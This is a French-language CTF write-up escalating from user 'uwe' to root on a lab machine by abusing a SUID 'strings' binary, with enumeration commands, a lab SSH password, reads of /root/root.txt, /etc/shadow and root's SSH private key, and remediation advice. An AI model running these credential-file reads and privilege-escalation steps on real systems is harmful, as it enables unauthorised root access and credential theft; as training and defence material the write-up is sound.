# Mefferts #2 — HK Now Store! (root.txt)

- **Catégorie :** cracking / privesc (boot-to-root)
- **Difficulté :** medium (1452 pts)
- **Cible :** `10.10.0.6` (Mefferts — CTF Exegol)
- **Objectif :** récupérer le `root.txt` (élévation de privilèges `uwe` → `root`)

> Pré-requis : avoir terminé Mefferts #1 et disposer d'un shell SSH en tant que `uwe`
> (`ssh uwe@10.10.0.6 -p 80`, mot de passe `FpZGUgw6AgYXZhbmNlci4gQWxvcnMg`).

---

## Résumé de la chaîne d'exploitation

```
Shell SSH en tant que uwe (depuis Mefferts #1)
  └─> Énumération privesc (sudo -l, SUID, capabilities, cron)
        └─> Binaire SUID anormal : /usr/bin/x86_64-linux-gnu-strings (strings SUID root)
              └─> GTFOBins : strings SUID = primitive de lecture de fichiers en tant que root
                    └─> strings /root/root.txt  →  flag root  🏁
```

---

## Techniques utilisées

- Énumération d'élévation de privilèges (sudo, SUID, capabilities, tâches cron)
- Abus de binaire SUID (GTFOBins) → primitive de lecture de fichiers arbitraires en tant que root

## Outils utilisés

`sudo`, `find`, `getcap`, `/usr/bin/x86_64-linux-gnu-strings`

---

## 1. Énumération des vecteurs d'escalade

Une fois connecté en SSH comme `uwe`, on passe en revue les vecteurs classiques de privesc.

```bash
# Droits sudo de l'utilisateur
sudo -l

# Contenu du home + flag user
ls -la ~
cat ~/user.txt

# Binaires SUID (exécutés avec les droits du propriétaire, souvent root)
find / -perm -4000 -type f 2>/dev/null

# Capabilities (autre voie d'escalade)
getcap -r / 2>/dev/null

# Tâches cron planifiées
cat /etc/crontab 2>/dev/null
ls -la /etc/cron.*
```

Sortie pertinente (`find / -perm -4000`) :

```
/usr/bin/mount
/usr/bin/passwd
/usr/bin/umount
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/newgrp
/usr/bin/su
/usr/bin/chsh
/usr/bin/x86_64-linux-gnu-strings      <-- ANORMAL
/usr/bin/sudo
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
```

**Analyse :** `sudo -l` ne donne rien d'exploitable (pas de règle sudo permissive), les capabilities et les cron ne présentent rien d'anormal. En revanche, la liste SUID contient un binaire **qui ne devrait jamais être SUID** : `/usr/bin/x86_64-linux-gnu-strings`. Tous les autres (`mount`, `passwd`, `su`, `sudo`…) sont des SUID root légitimes et standards sur un système Debian ; `strings` ne l'est pas. C'est le vecteur volontaire du challenge.

> Rappel : un binaire **SUID root** s'exécute avec l'UID effectif de son propriétaire (root), quel que soit l'utilisateur qui le lance. Si ce binaire permet de lire/écrire des fichiers ou de lancer des commandes, il devient une faille d'élévation de privilèges.

---

## 2. Abus du SUID `strings` (GTFOBins)

`strings` figure sur **GTFOBins** avec une exploitation SUID. Puisqu'il ne « drop » pas ses privilèges (il n'abandonne pas l'UID root effectif avant d'ouvrir le fichier cible), il peut **lire n'importe quel fichier du système en tant que root**. On s'en sert pour lire le flag protégé `/root/root.txt`.

```bash
/usr/bin/x86_64-linux-gnu-strings /root/root.txt
```

```
EPI{...}
```

**Explication :** `strings` extrait les suites de caractères imprimables d'un fichier. Lancé via le binaire SUID, l'ouverture du fichier `/root/root.txt` (normalement lisible seulement par root) se fait avec les droits root → son contenu s'affiche. Aucune écriture ni shell n'est nécessaire : une simple **primitive de lecture arbitraire** suffit à capturer le flag.

### Variante — shell root complet (optionnel)

La même primitive permet d'aller au-delà du simple flag, par exemple :

```bash
# Lire le hash de root pour le cracker ensuite (john/hashcat)
/usr/bin/x86_64-linux-gnu-strings /etc/shadow

# Ou récupérer la clé privée SSH de root pour un shell root complet
/usr/bin/x86_64-linux-gnu-strings /root/.ssh/id_rsa
```

Pour valider le challenge, la lecture de `/root/root.txt` est suffisante.

---

## 3. Récupération du flag root.txt

```bash
/usr/bin/x86_64-linux-gnu-strings /root/root.txt
```

```
EPI{...}
```

🏁 **Challenge validé (root.txt) — boot-to-root complet.**

---

## Remédiations (bonnes pratiques défensives)

- **Bit SUID injustifié** : retirer le SUID de `strings` (`chmod u-s /usr/bin/x86_64-linux-gnu-strings`). Aucun utilitaire de ce type ne devrait porter le bit SUID.
- **Audit régulier des binaires SUID/SGID** : surveiller la liste `find / -perm -4000 -o -perm -2000` et la comparer à une baseline connue ; alerter sur tout ajout.
- **Principe du moindre privilège** : n'accorder les privilèges élevés qu'aux binaires qui en ont strictement besoin, et préférer les capabilities ciblées au SUID root global quand c'est possible.
- **Protection des secrets** : `/root/root.txt`, `/etc/shadow` et les clés SSH ne doivent être lisibles que par root ; mais surtout, aucun chemin SUID ne doit permettre de contourner ces permissions.
